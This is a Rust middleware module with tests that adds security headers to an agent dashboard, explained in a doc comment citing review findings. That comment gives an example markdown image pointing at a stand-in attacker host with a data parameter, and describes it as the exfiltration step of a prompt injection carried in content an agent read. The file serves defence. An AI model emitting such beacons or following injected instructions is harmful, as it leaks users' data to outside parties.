//! Response hardening headers on every response of the main app (L10 and M7
//! of the 2026-11-13 review).
//!
//! * **`img-src 'self' data: blob:`** is the M7 fix. The dashboard renders
//!   transcript markdown, and a transcript can carry
//!   `![](https://attacker.example/x.png?d=…)` from any README or web page an
//!   agent read. Rendering it fetched that URL: a view beacon, and the last hop
//!   of a prompt-injection exfiltration. No dashboard asset is remote (the
//!   bundle references no foreign image, font or style), so only transcript
//!   content loses anything.
//! * **`frame-ancestors 'none'`** plus `X-Frame-Options: DENY` stop a foreign
//!   page from framing the dashboard and steering clicks (clickjacking). The
//!   CSRF guard cannot see that: a framed dashboard's requests are same-origin.
//! * **`object-src 'none'`, `base-uri 'self'`**: no plugins, no `<base>`
//!   hijack — neither is used.
//! * **`X-Content-Type-Options: nosniff`**: a response is only ever what its
//!   `Content-Type` says (the SPA serves scripts as JavaScript already).
//! * **`Referrer-Policy: no-referrer`**: following a link out of the dashboard
//!   does not hand the other site a local URL that names a project or session.
//!
//! Headers a handler already set are left alone. Not mounted on
//! [`crate::webhook_receiver_app`], which serves no browser content.

use axum::extract::Request;
use axum::http::{HeaderValue, header};
use axum::middleware::Next;
use axum::response::Response;

/// The policy; only these directives are set, so nothing else is restricted.
pub const CONTENT_SECURITY_POLICY: &str =
    "img-src 'self' data: blob:; object-src 'none'; base-uri 'self'; frame-ancestors 'none'";

/// Add the hardening headers to the response, keeping any a handler set.
pub async fn add(req: Request, next: Next) -> Response {
    let mut response = next.run(req).await;
    let headers = response.headers_mut();
    for (name, value) in [
        (header::CONTENT_SECURITY_POLICY, CONTENT_SECURITY_POLICY),
        (header::X_CONTENT_TYPE_OPTIONS, "nosniff"),
        (header::X_FRAME_OPTIONS, "DENY"),
        (header::REFERRER_POLICY, "no-referrer"),
    ] {
        headers
            .entry(name)
            .or_insert(HeaderValue::from_static(value));
    }
    response
}

#[cfg(test)]
mod tests {
    use super::*;
    use axum::Router;
    use axum::body::Body;
    use axum::http::{Request as HttpRequest, StatusCode};
    use axum::routing::get;
    use tower::ServiceExt as _;

    fn router() -> Router {
        Router::new()
            .route("/plain", get(|| async { "ok" }))
            .route(
                "/own-csp",
                get(|| async {
                    (
                        [(header::CONTENT_SECURITY_POLICY, "default-src 'none'")],
                        "ok",
                    )
                }),
            )
            .layer(axum::middleware::from_fn(add))
    }

    async fn headers_of(uri: &str) -> axum::http::HeaderMap {
        let response = router()
            .oneshot(
                HttpRequest::builder()
                    .uri(uri)
                    .body(Body::empty())
                    .expect("request"),
            )
            .await
            .expect("response");
        assert_eq!(response.status(), StatusCode::OK);
        response.headers().clone()
    }

    #[tokio::test]
    async fn every_response_carries_the_four_headers() {
        let headers = headers_of("/plain").await;
        assert_eq!(
            headers[header::CONTENT_SECURITY_POLICY],
            CONTENT_SECURITY_POLICY
        );
        assert_eq!(headers[header::X_CONTENT_TYPE_OPTIONS], "nosniff");
        assert_eq!(headers[header::X_FRAME_OPTIONS], "DENY");
        assert_eq!(headers[header::REFERRER_POLICY], "no-referrer");
    }

    #[tokio::test]
    async fn a_policy_the_handler_set_is_kept() {
        let headers = headers_of("/own-csp").await;
        assert_eq!(
            headers[header::CONTENT_SECURITY_POLICY],
            "default-src 'none'"
        );
        assert_eq!(headers[header::X_CONTENT_TYPE_OPTIONS], "nosniff");
    }

    /// M7: remote images are exactly what the policy refuses.
    #[test]
    fn the_policy_allows_only_local_images() {
        let img = CONTENT_SECURITY_POLICY
            .split(';')
            .map(str::trim)
            .find(|directive| directive.starts_with("img-src"))
            .expect("img-src present");
        assert_eq!(img, "img-src 'self' data: blob:");
        assert!(!CONTENT_SECURITY_POLICY.contains("https:"));
        assert!(!CONTENT_SECURITY_POLICY.contains('*'));
    }
}
